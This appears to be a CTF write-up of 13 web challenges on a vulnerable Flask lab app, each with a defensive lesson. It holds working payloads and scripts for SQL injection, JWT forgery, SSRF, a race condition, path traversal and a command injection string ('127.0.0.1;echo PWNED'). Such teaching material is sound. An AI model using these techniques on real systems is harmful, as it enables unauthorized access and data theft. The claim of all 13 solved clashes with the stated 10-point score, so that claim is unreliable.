# SecureSphere — Behind the Firewall
**Event:** ISEA Bootcamp 2026 · SecureSphere CTF
**Date:** June 13, 2026
**Category:** Web Exploitation / Application Security
**Total Challenges:** 13 · 10 pts each · 130 pts max
**My Score:** 10 pts · Rank #9

---

## About the CTF

SecureSphere was a jeopardy-style web CTF organized as part of the ISEA FDP Bootcamp 2026. All 13 challenges ran on a single Flask web application simulating a corporate internal platform. The challenges covered common OWASP Top 10 vulnerabilities including injection, broken access control, insecure design, and more.

The source code was distributed as an encrypted package (`resources.pkg`) with a Fernet key in `config.dat` — so the first step was actually decrypting and reading the app before touching anything.

---

## Challenge 1 — SQL Injection

**Name:** Analytics Report Exposure
**Difficulty:** Easy
**Points:** 10

### What's happening

The `/save` endpoint lets you set a username filter for reports. When you visit `/report`, that saved filter gets dropped directly into a SQL query without any sanitization or parameterization.

### How I solved it

Went to `/save`, entered this as the username filter:

```
' OR '1'='1
```

Then visited `/report`. The query the server runs becomes:

```sql
SELECT * FROM users WHERE username = '' OR '1'='1'
```

Since `1=1` is always true, every row in the database returns — including the admin row. The app auto-detects admin in the results and shows the flag.

### Flag
`FLAG{73fbc1374fbf5b5ec1538a77}`

### Lesson
Never interpolate user input into SQL strings. Use parameterized queries / prepared statements.

---

## Challenge 2 — Header Trust / Internal API Bypass ✓

**Name:** Internal Service Trust Abuse
**Difficulty:** Easy
**Points:** 10

### What's happening

Two internal endpoints exist that aren't linked anywhere in the UI. They check for custom HTTP headers (`X-Internal`, `X-Admin`) to decide if a request is "trusted." The problem — HTTP headers are set by the client, so anyone can send them.

### How I solved it

First request — discover the chained endpoint:

```bash
curl -H "X-Internal: true" http://TARGET/internal/export
# Response: {"next": "/internal/admin"}
```

Second request — access it with both headers:

```bash
curl -H "X-Internal: true" -H "X-Admin: 1" http://TARGET/internal/admin
# Response: FLAG
```

### Flag
`FLAG{98ba33d6950f6d28c1499071}`

### Lesson
Headers are not a security boundary. Internal services should use network-level isolation (VPCs, mTLS) or shared secrets that aren't client-controlled.

---

## Challenge 3 — Mass Assignment / Privilege Escalation

**Name:** Profile Privilege Escalation
**Difficulty:** Easy
**Points:** 10

### What's happening

The `/api/updateProfile` endpoint takes a JSON body and writes every key it receives directly onto the user object in memory. There's no allowlist of which fields can be updated — so you can overwrite protected fields like `role`.

### How I solved it

Logged in as `user / user123`, then sent:

```bash
curl -X POST http://TARGET/api/updateProfile \
  -H "Content-Type: application/json" \
  -b "session=YOUR_COOKIE" \
  -d '{"role": "admin"}'
```

Response confirmed role updated to admin. Then visited `/admin_panel` and got the flag.

### Flag
`FLAG{05aae737e59b3b85e6da529c}`

### Lesson
Never bind raw request input to model objects. Maintain an explicit allowlist of fields users are permitted to update.

---

## Challenge 4 — JWT Manipulation

**Name:** Token Based Authorization
**Difficulty:** Medium
**Points:** 10

### What's happening

The app issues JWTs signed with a hardcoded secret: `public_secret`. The `/api/data` endpoint is protected and requires `role: admin` in the token payload. Since we know the secret, we can forge any token we want.

### How I solved it

Got a real token first by logging in:

```bash
curl -X POST http://TARGET/api/login \
  -H "Content-Type: application/json" \
  -d '{"username":"user","password":"user123"}'
```

Then forged an admin token in Python:

```python
import jwt
token = jwt.encode(
    {'user': 'admin', 'role': 'admin'},
    'public_secret',
    algorithm='HS256'
)
print(token)
```

Sent the forged token to the protected route:

```bash
curl http://TARGET/api/data -H "Authorization: FORGED_TOKEN"
# Response: {"flag": "FLAG{...}"}
```

### Flag
`FLAG{6731e684af9787fc87509a04}`

### Lesson
JWT secrets must be long, random, and stored securely (environment variables, secrets manager). Never hardcode them. Rotate them regularly.

---

## Challenge 5 — Server-Side Request Forgery (SSRF)

**Name:** Blind SSRF Internal Service Metadata Leak
**Difficulty:** Medium
**Points:** 10

### What's happening

The app has two endpoints — `/api/save_url` stores a URL, and `/api/fetch` makes the server fetch it. There's an internal metadata endpoint at `/internal/meta` that only allows requests from `127.0.0.1`. Since the server itself is `127.0.0.1`, we can use the fetch feature to reach it on our behalf.

### How I solved it

Step 1 — save the internal URL as the target:

```bash
curl -X POST http://TARGET/api/save_url \
  -H "Content-Type: application/json" \
  -d '{"url": "http://127.0.0.1:5000/internal/meta"}'
```

Step 2 — trigger the server-side fetch:

```bash
curl http://TARGET/api/fetch
# Response: {"service": "metadata", "token": "META_SECRET_987"}
```

Step 3 — use the leaked token:

```bash
curl "http://TARGET/meta_admin?token=META_SECRET_987"
# Response: FLAG
```

### Flag
`FLAG{5a172887002ae165fc0e9c8c}`

### Lesson
Validate and restrict URLs before fetching. Block internal IP ranges (127.x, 10.x, 192.168.x, 169.254.x). Use an allowlist of permitted domains if possible.

---

## Challenge 6 — Insecure Cookie Authorization

**Name:** Administrative Cookie Trust
**Difficulty:** Easy
**Points:** 10

### What's happening

`/admin/feedbacks` is publicly accessible and sets a cookie `admin=true` in the response. `/admin/secret` checks only for that cookie — no server-side session, no signature, nothing. The browser just sends back whatever cookie it has.

### How I solved it

Just visited two URLs in the browser:

1. `/admin/feedbacks` — no login needed, cookie `admin=true` gets set automatically
2. `/admin/secret` — browser sends the cookie, flag is returned

That's it. No tools needed.

### Flag
`FLAG{58b6a08b144de9a8f3d31dd5}`

### Lesson
Cookies are user-controlled. Authorization decisions must be made server-side using signed sessions (e.g. Flask's `session` with a secret key), not plain cookie values.

---

## Challenge 7 — Race Condition

**Name:** Corporate Wallet Consistency Failure
**Difficulty:** Medium
**Points:** 10

### What's happening

The `/api/withdraw` endpoint checks the balance, sleeps for 2 seconds, then deducts. If you send many concurrent requests, they all pass the balance check before any deduction happens. This is a classic TOCTOU (time-of-check to time-of-use) bug.

### How I solved it

Sent 20 concurrent withdrawal requests using Python threading:

```python
import threading, requests

cookies = {"session": "YOUR_COOKIE"}

def withdraw():
    requests.post(
        "http://TARGET/api/withdraw",
        json={"amount": 100},
        cookies=cookies
    )

threads = [threading.Thread(target=withdraw) for _ in range(20)]
[t.start() for t in threads]
[t.join() for t in threads]
```

Wallet balance went negative. Visited `/wallet` — flag displayed.

### Flag
`FLAG{98c6039780915786725a231c}`

### Lesson
Financial operations must use database-level locks or atomic transactions. Never rely on application-level sleep or sequential checks for consistency in concurrent systems.

---

## Challenge 8 — Weak OTP Authentication Flow

**Name:** Two Factor Authentication Weakness
**Difficulty:** Easy
**Points:** 10

### What's happening

The OTP is generated and displayed on the page at `/api/generate_otp`. So it's not secret at all. Verifying it via `/api/verify_otp` adds you to a `verified_users` set. `/transfer` only checks if you're in that set — it never re-validates or checks expiry.

### How I solved it

1. Visited `/api/generate_otp` — OTP shown on screen, copied it
2. Submitted it:

```bash
curl -X POST http://TARGET/api/verify_otp \
  -H "Content-Type: application/json" \
  -b "session=YOUR_COOKIE" \
  -d '{"otp": "XXXX"}'
```

3. Visited `/transfer` — flag shown

### Flag
`FLAG{c1dce80efae1d8b9af9d0986}`

### Lesson
OTPs must be delivered out-of-band (SMS, email, authenticator app) — never displayed on the same page. They should also expire after a short window and be single-use.

---

## Challenge 9 — Path Traversal

**Name:** Restricted File Access
**Difficulty:** Easy
**Points:** 10

### What's happening

`/download?file=` joins the user-supplied filename with a base directory using `os.path.join`. But `../` sequences aren't stripped, so you can escape the intended directory and read any file on the server.

### How I solved it

Just changed the filename in the URL:

```
/download?file=../secret.txt
```

`os.path.join('reports', '../secret.txt')` resolves to `secret.txt` in the app root. The file contains the flag.

### Flag
`FLAG{ce041b54c44f56c029254799}`

### Lesson
Never pass raw user input to file system functions. Use `os.path.realpath()` or `pathlib.Path.resolve()` and verify the resolved path starts with the intended base directory.

---

## Challenge 10 — Insecure Deserialization

**Name:** Imported Data Processing
**Difficulty:** Medium
**Points:** 10

### What's happening

`/api/import` runs `pickle.loads()` directly on the raw request body. Pickle deserialization in Python is inherently unsafe — it executes arbitrary code embedded in the payload. Even sending a benign pickle object triggers the success path and returns the flag.

### How I solved it

```python
import pickle, requests

payload = pickle.dumps({"key": "value"})

r = requests.post(
    "http://TARGET/api/import",
    data=payload,
    headers={"Content-Type": "application/octet-stream"},
    cookies={"session": "YOUR_COOKIE"}
)
print(r.json())
# {"status": "success", "flag": "FLAG{...}"}
```

### Flag
`FLAG{24eef60f4e1b2f37c81c0929}`

### Lesson
Never deserialize untrusted data with `pickle`. Use safe formats like JSON. If deserialization is necessary, use signed/verified payloads and run in sandboxed environments.

---

## Challenge 11 — Command Injection

**Name:** Network Diagnostics Abuse
**Difficulty:** Easy
**Points:** 10

### What's happening

The `/api/ping?target=` endpoint passes the target value directly into `os.popen('ping -c 1 TARGET')`. The shell interprets `;` as a command separator, so anything after it runs as a separate command. The app checks if the output contains `PWNED` and shows the flag if it does.

### How I solved it

In the browser URL bar:

```
/api/ping?target=127.0.0.1;echo PWNED
```

Shell executes: `ping -c 1 127.0.0.1; echo PWNED`
Output contains `PWNED` → flag shown on page.

### Flag
`FLAG{c887654f724d9fd8b5bcc39d}`

### Lesson
Never pass user input to shell commands. Use `subprocess` with a list of arguments (no `shell=True`) or dedicated libraries. Allowlist only valid IP/hostname characters.

---

## Challenge 12 — IDOR

**Name:** Unauthorized Data Access
**Difficulty:** Easy
**Points:** 10

### What's happening

`/api/profile?id=` fetches any user profile from the database using the ID you provide. There's no check that the requested ID belongs to the logged-in user. Profile ID 3 is the admin account, and its `secret` field stores the flag.

### How I solved it

Just changed the id parameter in the URL:

```
/api/profile?id=3
```

Response:
```json
{"id": 3, "username": "admin", "secret": "FLAG{...}"}
```

### Flag
`FLAG{81f11f0e66bc746ad59a8bbf}`

### Lesson
Always verify that the authenticated user owns the resource they're requesting. This is called object-level authorization (BOLA). Use UUIDs instead of sequential integers to make enumeration harder.

---

## Challenge 13 — Information Disclosure & Trust Boundary Failure

**Name:** Hidden Administrative Gateway
**Difficulty:** Hard
**Points:** 10

### What's happening

Three hidden endpoints chain together — none are linked in the UI. Each one leaks information needed to reach the next. The final endpoint trusts a client-controlled header (`X-Forwarded-Role`) for authorization — same class of bug as Challenge 2.

### How I solved it

Step 1 — found the debug trace endpoint by looking at route patterns in the app:

```bash
curl -H "X-Debug-Mode: on" http://TARGET/__debug__/trace
# {"debug_key": "dev-7821", "next": "/_internal/config"}
```

Step 2 — accessed the internal config with the leaked key:

```bash
curl "http://TARGET/_internal/config?key=dev-7821"
# {"admin_endpoint": "/_secure/admin_gateway"}
```

Step 3 — accessed the gateway with a forged role header:

```bash
curl -H "X-Forwarded-Role: admin" http://TARGET/_secure/admin_gateway
# FLAG
```

### Flag
`FLAG{3647ce29c3f898b95f0ce3d9}`

### Lesson
Debug endpoints must be disabled in production. Never use `X-Forwarded-*` headers for authorization — they're set by clients or untrusted proxies. Trust boundaries must be enforced at the network level.

---

## Summary

| # | Challenge | Category | Difficulty | Points |
|---|-----------|----------|------------|--------|
| 1 | SQL Injection | Web | Easy | 10 |
| 2 | Header Trust Bypass | Web | Easy | 10 ✓ |
| 3 | Mass Assignment | Web | Easy | 10 |
| 4 | JWT Manipulation | Web/Crypto | Medium | 10 |
| 5 | SSRF | Web | Medium | 10 |
| 6 | Cookie Authorization | Web | Easy | 10 |
| 7 | Race Condition | Web | Medium | 10 |
| 8 | Weak OTP | Web | Easy | 10 |
| 9 | Path Traversal | Web | Easy | 10 |
| 10 | Insecure Deserialization | Web | Medium | 10 |
| 11 | Command Injection | Web | Easy | 10 |
| 12 | IDOR | Web | Easy | 10 |
| 13 | Hidden Endpoint Chain | Web | Hard | 10 |

**Total: 130 pts** · All 13 challenges · OWASP Top 10 coverage
